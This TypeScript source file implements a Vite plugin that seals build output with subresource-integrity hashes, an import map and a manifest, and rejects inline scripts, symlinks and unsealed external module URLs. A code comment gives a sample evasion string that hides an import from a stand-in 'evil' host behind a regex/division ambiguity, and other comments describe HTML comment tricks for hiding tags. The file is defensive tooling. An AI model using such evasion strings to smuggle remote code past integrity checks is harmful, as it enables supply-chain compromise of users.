import { lstat, readdir, readFile, realpath, writeFile } from "node:fs/promises"
import { join, resolve, sep } from "node:path"
import type { Capability, EthAddress, IntegrityHash } from "@stax/core"
import {
  computeSri,
  normalizeCanonicalResourcePath,
  sealManifest,
  type SealedManifestResult,
  type SriAlgorithm,
} from "./verifier.ts"

const SEAL_MARKER = "data-stax-sri"
const CRITICAL_HTML_ATTRS = new Set(["src", "href", "integrity", "crossorigin", "rel"])

const EXTERNAL_SPECIFIER_PREFIXES = [
  "http://",
  "https://",
  "//",
  "data:",
  "blob:",
  "javascript:",
  "file:",
]

/**
 * Quote-aware HTML attribute parser that handles `>` inside quoted values cleanly
 * and rejects duplicate security-critical attributes (e.g. duplicate `src` or `href`).
 */
function parseAttributes(raw: string): Map<string, string> {
  const attrs = new Map<string, string>()
  let i = 0
  const len = raw.length

  const isSpace = (ch: string) => ch === " " || ch === "\t" || ch === "\n" || ch === "\r" || ch === "\f"

  while (i < len) {
    while (i < len && (isSpace(raw[i]!) || raw[i] === "/")) i++
    if (i >= len) break

    const nameStart = i
    while (i < len && !isSpace(raw[i]!) && raw[i] !== "=" && raw[i] !== "/" && raw[i] !== ">") {
      i++
    }
    const name = raw.slice(nameStart, i).toLowerCase()
    if (name.length === 0) {
      i++
      continue
    }

    while (i < len && isSpace(raw[i]!)) i++
    let value = ""
    if (i < len && raw[i] === "=") {
      i++
      while (i < len && isSpace(raw[i]!)) i++
      if (i < len && (raw[i] === '"' || raw[i] === "'")) {
        const quote = raw[i]!
        i++
        const valStart = i
        while (i < len && raw[i] !== quote) i++
        if (i >= len) {
          throw new Error(`stax-integrity: unclosed quoted attribute "${name}"`)
        }
        value = raw.slice(valStart, i)
        i++ // consume closing quote
      } else {
        const valStart = i
        while (i < len && !isSpace(raw[i]!) && raw[i] !== ">") i++
        value = raw.slice(valStart, i)
      }
    }

    if (CRITICAL_HTML_ATTRS.has(name) && attrs.has(name)) {
      throw new Error(`stax-integrity: duplicate attribute "${name}" is forbidden`)
    }
    attrs.set(name, value)
  }

  return attrs
}

function escapeAttr(val: string): string {
  return val.replace(/&/g, "&amp;").replace(/"/g, "&quot;")
}

function formatTag(name: string, attrs: Map<string, string>): string {
  let out = `<${name}`
  for (const [k, v] of attrs) {
    out += v === "" ? ` ${k}` : ` ${k}="${escapeAttr(v)}"`
  }
  return `${out}>`
}

function requirePin(ref: string, pins: Readonly<Record<string, IntegrityHash>>): IntegrityHash {
  if (!ref.startsWith("/") || ref.startsWith("//") || /[?#]/.test(ref)) {
    throw new Error(`stax-integrity: cannot pin non-same-origin reference ${JSON.stringify(ref)}`)
  }
  let canonical: string
  try {
    canonical = normalizeCanonicalResourcePath(ref)
  } catch (err) {
    throw new Error(
      `stax-integrity: invalid resource path ${JSON.stringify(ref)}: ${
        err instanceof Error ? err.message : String(err)
      }`,
    )
  }
  if (canonical !== ref) {
    throw new Error(`stax-integrity: non-canonical asset reference ${JSON.stringify(ref)}`)
  }
  const pin = pins[canonical]
  if (!pin) {
    throw new Error(`stax-integrity: referenced asset ${ref} was not emitted in dist/`)
  }
  return pin
}

interface ScannedHtmlTag {
  readonly start: number
  readonly end: number
  readonly tagName: "script" | "link"
  readonly rawAttrs: string
}

/**
 * Quote-aware HTML scanner locating every `<script ...>` and `<link ...>` start tag.
 * Skips HTML comments with the tokenizer's own closing rules and NEVER terminates a start tag
 * on `>` inside a quoted attribute value. A quote opens a value only directly after `=`.
 */
function scanScriptAndLinkTags(html: string): ReadonlyArray<ScannedHtmlTag> {
  const tags: Array<ScannedHtmlTag> = []
  const len = html.length
  let i = 0

  while (i < len) {
    // Skip HTML comments exactly as the HTML tokenizer does. `<!-->` and `<!--->` are complete
    // (empty) comments, and `--!>` also closes a comment. Treating `<!-->` as an open comment
    // would hide every tag up to the next `-->` from this scanner while the browser runs them.
    if (html.startsWith("<!--", i)) {
      const body = i + 4
      if (html[body] === ">") {
        i = body + 1
        continue
      }
      if (html.startsWith("->", body)) {
        i = body + 2
        continue
      }
      const dashClose = html.indexOf("-->", body)
      const bangClose = html.indexOf("--!>", body)
      if (dashClose < 0 && bangClose < 0) {
        i = len
      } else if (bangClose < 0 || (dashClose >= 0 && dashClose < bangClose)) {
        i = dashClose + 3
      } else {
        i = bangClose + 4
      }
      continue
    }

    if (html[i] !== "<") {
      i++
      continue
    }

    const rest = html.slice(i + 1)
    const match = /^(script|link)(?=[\s/>])/i.exec(rest)
    if (!match) {
      i++
      continue
    }

    const tagName = match[1]!.toLowerCase() as "script" | "link"
    const attrsStart = i + 1 + match[1]!.length
    let j = attrsStart
    let quote: '"' | "'" | null = null
    let closed = false
    // A quote character opens a quoted value only as the first character of an attribute
    // value, right after `=`. Anywhere else (`a=it's`, or inside an attribute name) the HTML
    // tokenizer keeps it as a literal character, and so must this scanner: otherwise a stray
    // apostrophe swallows the `>` and every following tag up to the next apostrophe.
    let expectValue = false
    let inUnquotedValue = false
    const isHtmlSpace = (c: string) => c === " " || c === "\t" || c === "\n" || c === "\r" || c === "\f"

    while (j < len) {
      const ch = html[j]!
      if (quote !== null) {
        if (ch === quote) {
          quote = null
        }
        j++
        continue
      }
      if (ch === ">") {
        closed = true
        break
      }
      if (inUnquotedValue) {
        if (isHtmlSpace(ch)) inUnquotedValue = false
        j++
        continue
      }
      if (expectValue) {
        if (isHtmlSpace(ch)) {
          j++
          continue
        }
        expectValue = false
        if (ch === '"' || ch === "'") {
          quote = ch
        } else {
          inUnquotedValue = true
        }
        j++
        continue
      }
      if (ch === "=") expectValue = true
      j++
    }

    if (!closed || quote !== null) {
      throw new Error(`stax-integrity: malformed unclosed <${tagName}> start tag`)
    }

    tags.push({
      start: i,
      end: j + 1,
      tagName,
      rawAttrs: html.slice(attrsStart, j),
    })

    i = j + 1
  }

  return tags
}

/**
 * Seals an HTML entrypoint by injecting `integrity` and `crossorigin="anonymous"` on every
 * `<script src>` and `<link rel="stylesheet|modulepreload|preload">`, failing hard on inline scripts
 * or unpinned assets, and prepending a module integrity import map.
 */
export function sealHtml(html: string, pins: Readonly<Record<string, IntegrityHash>>): string {
  if (html.includes(SEAL_MARKER)) {
    throw new Error("stax-integrity: HTML entrypoint is already sealed")
  }

  const tags = scanScriptAndLinkTags(html)
  if (tags.length === 0) {
    throw new Error("stax-integrity: HTML entrypoint references no script or link resources")
  }

  const pinned = new Set<string>()
  const firstTagOffset = tags[0]!.start
  let out = ""
  let cursor = 0

  for (const tag of tags) {
    out += html.slice(cursor, tag.start)
    const attrs = parseAttributes(tag.rawAttrs)

    if (tag.tagName === "script") {
      const src = attrs.get("src")
      if (src === undefined) {
        throw new Error("stax-integrity: inline <script> forbidden; move code into a bundled module")
      }
      attrs.set("integrity", requirePin(src, pins))
      attrs.set("crossorigin", "anonymous")
      pinned.add(src)
      out += formatTag("script", attrs)
    } else {
      const rels = (attrs.get("rel") ?? "").toLowerCase().split(/\s+/)
      if (!rels.some((r) => r === "stylesheet" || r === "modulepreload" || r === "preload")) {
        out += html.slice(tag.start, tag.end)
      } else {
        const href = attrs.get("href") ?? ""
        attrs.set("integrity", requirePin(href, pins))
        attrs.set("crossorigin", "anonymous")
        pinned.add(href)
        out += formatTag("link", attrs)
      }
    }

    cursor = tag.end
  }
  out += html.slice(cursor)

  for (const path of Object.keys(pins)) {
    if (path.endsWith(".css") && !pinned.has(path)) {
      throw new Error(`stax-integrity: emitted stylesheet ${path} is not linked from index.html`)
    }
  }

  const modules = Object.keys(pins)
    .filter((p) => /\.m?js$/.test(p))
    .sort()
  const importMap = JSON.stringify({
    integrity: Object.fromEntries(modules.map((m) => [m, pins[m]])),
  }).replace(/</g, "\\u003c")

  const mapTag = `<script type="importmap" ${SEAL_MARKER}>${importMap}</script>\n  `
  return out.slice(0, firstTagOffset) + mapTag + out.slice(firstTagOffset)
}

interface JsToken {
  readonly kind: "ident" | "string" | "punct"
  readonly value: string
}

const REGEX_PRECEDING_KEYWORDS = new Set([
  "return",
  "throw",
  "case",
  "typeof",
  "void",
  "delete",
  "in",
  "instanceof",
  "of",
  "await",
  "yield",
  "else",
  "do",
])

/** Keywords whose parenthesized header is followed by a statement, where `/` starts a regex. */
const CONTROL_HEADER_KEYWORDS = new Set(["if", "while", "for", "with"])

const REGEX_PRECEDING_PUNCTS = new Set([
  "=",
  "(",
  "[",
  "{",
  ",",
  ";",
  ":",
  "!",
  "?",
  "&",
  "|",
  "^",
  "~",
  "+",
  "-",
  "*",
  "%",
  "<",
  ">",
])

function decodeJsStringLiteral(raw: string): string {
  let out = ""
  for (let i = 0; i < raw.length; i++) {
    const ch = raw[i]!
    if (ch !== "\\" || i + 1 >= raw.length) {
      out += ch
      continue
    }
    const next = raw[i + 1]!
    if (next === "x" && i + 3 < raw.length && /^[0-9a-fA-F]{2}$/.test(raw.slice(i + 2, i + 4))) {
      out += String.fromCharCode(Number.parseInt(raw.slice(i + 2, i + 4), 16))
      i += 3
    } else if (next === "u" && raw[i + 2] === "{") {
      const endBrace = raw.indexOf("}", i + 3)
      if (endBrace > i + 3 && /^[0-9a-fA-F]+$/.test(raw.slice(i + 3, endBrace))) {
        const cp = Number.parseInt(raw.slice(i + 3, endBrace), 16)
        if (cp <= 0x10ffff) {
          out += String.fromCodePoint(cp)
          i = endBrace
          continue
        }
      }
      out += next
      i++
    } else if (
      next === "u" &&
      i + 5 < raw.length &&
      /^[0-9a-fA-F]{4}$/.test(raw.slice(i + 2, i + 6))
    ) {
      out += String.fromCharCode(Number.parseInt(raw.slice(i + 2, i + 6), 16))
      i += 5
    } else if (next === "n") {
      out += "\n"
      i++
    } else if (next === "r") {
      out += "\r"
      i++
    } else if (next === "t") {
      out += "\t"
      i++
    } else if (next === "\n") {
      i++
    } else if (next === "\r" && raw[i + 2] === "\n") {
      i += 2
    } else {
      out += next
      i++
    }
  }
  return out
}

function tokenizeJs(source: string): ReadonlyArray<JsToken> {
  const tokens: Array<JsToken> = []
  const len = source.length
  let i = 0

  // `)` is ambiguous: after `f(x)` a slash divides, after `if (x)` it starts a regex literal.
  // Track which open parens belong to a control-flow header so the closing paren can tell.
  // Without this, `if (x) /'/; import "https://evil/a.js"; //'/` tokenizes the slash as a
  // division, then reads `'/; import ... //'` as one string and hides the import.
  const parenIsControlHeader: Array<boolean> = []
  let lastCloseParenWasControlHeader = false

  const canStartRegex = (): boolean => {
    const prev = tokens[tokens.length - 1]
    if (!prev) return true
    if (prev.kind === "punct" && prev.value === ")") return lastCloseParenWasControlHeader
    if (prev.kind === "punct") return REGEX_PRECEDING_PUNCTS.has(prev.value)
    if (prev.kind === "ident") return REGEX_PRECEDING_KEYWORDS.has(prev.value)
    return false
  }

  while (i < len) {
    const ch = source[i]!
    // Whitespace
    if (ch === " " || ch === "\t" || ch === "\n" || ch === "\r" || ch === "\f" || ch === "\v") {
      i++
      continue
    }
    // Line comment
    if (ch === "/" && source[i + 1] === "/") {
      i += 2
      while (i < len && source[i] !== "\n" && source[i] !== "\r") i++
      continue
    }
    // Block comment
    if (ch === "/" && source[i + 1] === "*") {
      const close = source.indexOf("*/", i + 2)
      i = close < 0 ? len : close + 2
      continue
    }
    // Regex literal
    if (ch === "/" && canStartRegex()) {
      i++
      let inClass = false
      while (i < len) {
        const c = source[i]!
        if (c === "\\") {
          i += 2
          continue
        }
        if (c === "[") {
          inClass = true
        } else if (c === "]") {
          inClass = false
        } else if (c === "/" && !inClass) {
          i++
          while (i < len && /[a-zA-Z]/.test(source[i]!)) i++
          break
        } else if (c === "\n" || c === "\r") {
          break
        }
        i++
      }
      tokens.push({ kind: "punct", value: "/re/" })
      continue
    }
    // Single or double quoted string
    if (ch === '"' || ch === "'") {
      const quote = ch
      i++
      const start = i
      while (i < len) {
        const c = source[i]!
        if (c === "\\") {
          i += 2
          continue
        }
        if (c === quote) break
        i++
      }
      tokens.push({ kind: "string", value: decodeJsStringLiteral(source.slice(start, i)) })
      if (i < len) i++
      continue
    }
    // Template literal
    if (ch === "`") {
      i++
      const start = i
      let hasExpr = false
      let depth = 0
      while (i < len) {
        const c = source[i]!
        if (c === "\\") {
          i += 2
          continue
        }
        if (c === "$" && source[i + 1] === "{") {
          hasExpr = true
          depth++
          i += 2
          continue
        }
        if (depth > 0) {
          if (c === "{") depth++
          else if (c === "}") depth--
          i++
          continue
        }
        if (c === "`") break
        i++
      }
      if (!hasExpr) {
        tokens.push({ kind: "string", value: decodeJsStringLiteral(source.slice(start, i)) })
      } else {
        tokens.push({ kind: "punct", value: "`tpl`" })
      }
      if (i < len) i++
      continue
    }
    // Identifier / keyword
    if (/[A-Za-z_$]/.test(ch)) {
      const start = i
      i++
      while (i < len && /[A-Za-z0-9_$]/.test(source[i]!)) i++
      tokens.push({ kind: "ident", value: source.slice(start, i) })
      continue
    }
    // Numbers (consume so `.` in `1.5` isn't misread as property access)
    if (/[0-9]/.test(ch)) {
      i++
      while (i < len && /[0-9a-zA-Z._]/.test(source[i]!)) i++
      tokens.push({ kind: "punct", value: "num" })
      continue
    }
    // Punctuation
    if (ch === "(") {
      const before = tokens[tokens.length - 1]
      const beforeBefore = tokens[tokens.length - 2]
      const isMemberName = beforeBefore?.kind === "punct" && beforeBefore.value === "."
      parenIsControlHeader.push(
        before?.kind === "ident" && CONTROL_HEADER_KEYWORDS.has(before.value) && !isMemberName,
      )
    } else if (ch === ")") {
      lastCloseParenWasControlHeader = parenIsControlHeader.pop() ?? false
    }
    tokens.push({ kind: "punct", value: ch })
    i++
  }

  return tokens
}

/**
 * Extracts static ES module `import` / `export ... from` specifiers and literal dynamic
 * `import("...")` specifiers from emitted JavaScript/MJS source.
 */
export function extractModuleSpecifiers(source: string): ReadonlyArray<string> {
  const tokens = tokenizeJs(source)
  const specifiers: Array<string> = []
  const n = tokens.length

  for (let i = 0; i < n; i++) {
    const tok = tokens[i]!
    const prev = i > 0 ? tokens[i - 1] : undefined
    const next = i + 1 < n ? tokens[i + 1] : undefined

    if (tok.kind !== "ident") continue
    if (prev?.kind === "punct" && prev.value === ".") continue

    if (tok.value === "import") {
      if (!next) continue
      // Skip object property key `{ import: ... }` and `import.meta`
      if (next.kind === "punct" && (next.value === ":" || next.value === ".")) continue
      // Side-effect import: `import "spec"`
      if (next.kind === "string") {
        specifiers.push(next.value)
        continue
      }
      // Dynamic import with literal specifier: `import("spec")`
      if (next.kind === "punct" && next.value === "(") {
        const arg = tokens[i + 2]
        const close = tokens[i + 3]
        if (arg?.kind === "string" && close?.kind === "punct" && (close.value === ")" || close.value === ",")) {
          specifiers.push(arg.value)
        }
        continue
      }
      // Static import clause: `import ... from "spec"`
      let braceDepth = 0
      for (let j = i + 1; j < n; j++) {
        const t = tokens[j]!
        if (t.kind === "punct" && t.value === "{") braceDepth++
        else if (t.kind === "punct" && t.value === "}") braceDepth = Math.max(0, braceDepth - 1)
        else if (braceDepth === 0 && t.kind === "punct" && (t.value === ";" || t.value === "=")) break
        else if (braceDepth === 0 && t.kind === "ident" && t.value === "from") {
          const spec = tokens[j + 1]
          if (spec?.kind === "string") {
            specifiers.push(spec.value)
          }
          break
        }
      }
    } else if (tok.value === "export") {
      if (!next) continue
      if (next.kind === "punct" && next.value === ":") continue
      // Only `export * ... from "spec"`, `export { ... } from "spec"`, or `export type { ... } from "spec"`
      let startIdx = i + 1
      if (next.kind === "ident" && next.value === "type") {
        startIdx = i + 2
      }
      const head = tokens[startIdx]
      if (!head || head.kind !== "punct" || (head.value !== "*" && head.value !== "{")) {
        continue
      }
      let braceDepth = 0
      for (let j = startIdx; j < n; j++) {
        const t = tokens[j]!
        if (t.kind === "punct" && t.value === "{") braceDepth++
        else if (t.kind === "punct" && t.value === "}") braceDepth = Math.max(0, braceDepth - 1)
        else if (braceDepth === 0 && t.kind === "punct" && (t.value === ";" || t.value === "=")) break
        else if (braceDepth === 0 && t.kind === "ident" && t.value === "from") {
          const spec = tokens[j + 1]
          if (spec?.kind === "string") {
            specifiers.push(spec.value)
          }
          break
        }
      }
    }
  }

  return specifiers
}

/**
 * Rejects any external module URL specifier (`http://`, `https://`, `//`, `data:`, etc.)
 * in an emitted JS/MJS bundle that is not sealed in the closed manifest.
 */
export function assertNoExternalModuleSpecifiers(
  filePath: string,
  source: string,
  sealedPaths: ReadonlySet<string>,
): void {
  const specifiers = extractModuleSpecifiers(source)
  for (const spec of specifiers) {
    const trimmed = spec.trim()
    const lower = trimmed.toLowerCase()
    const isExternal = EXTERNAL_SPECIFIER_PREFIXES.some((prefix) => lower.startsWith(prefix))
    if (isExternal && !sealedPaths.has(trimmed)) {
      throw new Error(
        `stax-integrity: external module specifier ${JSON.stringify(spec)} in ${filePath} is not sealed in manifest`,
      )
    }
  }
}

export interface StaxIntegrityPluginOptions {
  readonly appName: string
  readonly appVersion: string
  readonly creator?: EthAddress
  readonly capabilities?: ReadonlyArray<Capability>
  readonly sources?: ReadonlyArray<string>
  readonly algorithm?: SriAlgorithm
}

async function collectFiles(distDir: string): Promise<Map<string, Uint8Array>> {
  const root = resolve(distDir)
  const rootStat = await lstat(root)
  if (rootStat.isSymbolicLink()) {
    throw new Error(`stax-integrity: dist root directory must not be a symlink: ${distDir}`)
  }
  const rootReal = await realpath(root)
  const collectedPaths: Array<{ readonly relPath: string; readonly absPath: string }> = []

  const walk = async (currentDir: string, relPrefix: string): Promise<void> => {
    const entries = await readdir(currentDir, { withFileTypes: true })
    entries.sort((a, b) => a.name.localeCompare(b.name))
    for (const entry of entries) {
      const absPath = join(currentDir, entry.name)
      const relPath = `${relPrefix}/${entry.name}`
      const st = await lstat(absPath)
      if (entry.isSymbolicLink() || st.isSymbolicLink()) {
        throw new Error(`stax-integrity: symlink forbidden inside dist directory: ${relPath}`)
      }
      if (st.isDirectory()) {
        await walk(absPath, relPath)
      } else if (st.isFile()) {
        if (relPath === "/stax.json") continue
        const fileReal = await realpath(absPath)
        if (!fileReal.startsWith(`${rootReal}${sep}`)) {
          throw new Error(`stax-integrity: file escapes dist root directory: ${relPath}`)
        }
        const canonical = normalizeCanonicalResourcePath(relPath)
        collectedPaths.push({ relPath: canonical, absPath })
      } else {
        throw new Error(`stax-integrity: unsupported special file inside dist directory: ${relPath}`)
      }
    }
  }

  await walk(root, "")
  collectedPaths.sort((a, b) => a.relPath.localeCompare(b.relPath))

  const files = new Map<string, Uint8Array>()
  for (const item of collectedPaths) {
    files.set(item.relPath, new Uint8Array(await readFile(item.absPath)))
  }
  return files
}

/**
 * Seals a Vite build output directory:
 *  1. Collects regular files while refusing any symlinks inside `dist/`
 *  2. Scans emitted `.js`/`.mjs` bundles and rejects unsealed external module URLs
 *  3. Computes SRI digests for all emitted assets
 *  4. Rewrites `/index.html` with `integrity` + `crossorigin="anonymous"` and module import map
 *  5. Re-hashes the sealed `/index.html` and writes deterministic `stax.json`
 */
export async function sealDistDirectory(
  distDir: string,
  options: StaxIntegrityPluginOptions,
): Promise<SealedManifestResult> {
  const alg = options.algorithm ?? "sha384"
  const root = resolve(distDir)
  const files = await collectFiles(root)
  const rawHtmlBytes = files.get("/index.html")
  if (!rawHtmlBytes) {
    throw new Error("stax-integrity: dist directory contains no /index.html")
  }

  const sealedPaths = new Set<string>(files.keys())
  const decoder = new TextDecoder()
  for (const [path, bytes] of files) {
    if (/\.m?js$/i.test(path)) {
      assertNoExternalModuleSpecifiers(path, decoder.decode(bytes), sealedPaths)
    }
  }

  const assetPins: Record<string, IntegrityHash> = {}
  for (const [p, bytes] of files) {
    assetPins[p] = await computeSri(bytes, alg)
  }

  const sealedHtml = sealHtml(decoder.decode(rawHtmlBytes), assetPins)
  const sealedHtmlBytes = new TextEncoder().encode(sealedHtml)
  await writeFile(join(root, "index.html"), sealedHtmlBytes)
  files.set("/index.html", sealedHtmlBytes)

  const sealed = await sealManifest(files, {
    appName: options.appName,
    appVersion: options.appVersion,
    entrypoint: "/index.html",
    ...(options.creator !== undefined ? { creator: options.creator } : {}),
    capabilities: options.capabilities ?? [],
    ...(options.sources !== undefined ? { sources: options.sources } : {}),
    algorithm: alg,
  })

  await writeFile(join(root, "stax.json"), `${sealed.manifestJson}\n`, "utf8")
  return sealed
}

export interface MinimalVitePlugin {
  readonly name: string
  readonly configResolved: (config: {
    readonly command: string
    readonly root: string
    readonly build: { readonly outDir: string }
  }) => void
  readonly buildEnd: (error?: Error) => void
  readonly closeBundle: () => Promise<void>
}

/**
 * Vite `closeBundle` plugin computing SRI digests, injecting `integrity` + `crossorigin="anonymous"`
 * into HTML entrypoints, and emitting `stax.json`.
 *
 * Vite calls `closeBundle` even when the build failed. Sealing then would read the previous
 * build's output and report a misleading error, so a failed build is never sealed and the
 * bundler's own error stays visible.
 */
export function staxIntegrityVitePlugin(options: StaxIntegrityPluginOptions): MinimalVitePlugin {
  let resolvedConfig:
    | { readonly command: string; readonly root: string; readonly build: { readonly outDir: string } }
    | undefined
  let buildFailed = false
  return {
    name: "stax-integrity",
    configResolved(config) {
      resolvedConfig = config
    },
    buildEnd(error) {
      buildFailed = error !== undefined
    },
    async closeBundle() {
      if (!resolvedConfig || resolvedConfig.command !== "build" || buildFailed) return
      const outDir = resolve(resolvedConfig.root, resolvedConfig.build.outDir)
      await sealDistDirectory(outDir, options)
    },
  }
}

const BASE64_SUFFIX = "?base64"
const BASE64_PREFIX = "\0stax-base64:"

export interface WasmBase64Plugin {
  readonly name: string
  readonly enforce: "pre"
  readonly resolveId: (
    this: { resolve: (source: string, importer?: string) => Promise<{ readonly id: string } | null> },
    source: string,
    importer?: string,
  ) => Promise<string | null>
  readonly load: (id: string) => Promise<string | null>
}

/**
 * Vite plugin that resolves `import text from "some/file.wasm?base64"` to the file's base64
 * text. The bytes become part of a JavaScript chunk, so the sealed manifest and the import
 * map integrity cover them like any other code. Only `.wasm` files are accepted.
 */
export function wasmBase64Plugin(): WasmBase64Plugin {
  return {
    name: "stax-wasm-base64",
    enforce: "pre",
    async resolveId(source, importer) {
      if (!source.endsWith(BASE64_SUFFIX)) return null
      const target = source.slice(0, -BASE64_SUFFIX.length)
      if (!target.endsWith(".wasm")) {
        throw new Error(`stax-wasm-base64: only .wasm files can be inlined, got ${target}`)
      }
      const resolved = await this.resolve(target, importer)
      if (resolved === null) {
        throw new Error(`stax-wasm-base64: cannot resolve ${target}`)
      }
      return `${BASE64_PREFIX}${resolved.id}`
    },
    async load(id) {
      if (!id.startsWith(BASE64_PREFIX)) return null
      const bytes = await readFile(id.slice(BASE64_PREFIX.length))
      return `export default ${JSON.stringify(Buffer.from(bytes).toString("base64"))}`
    },
  }
}
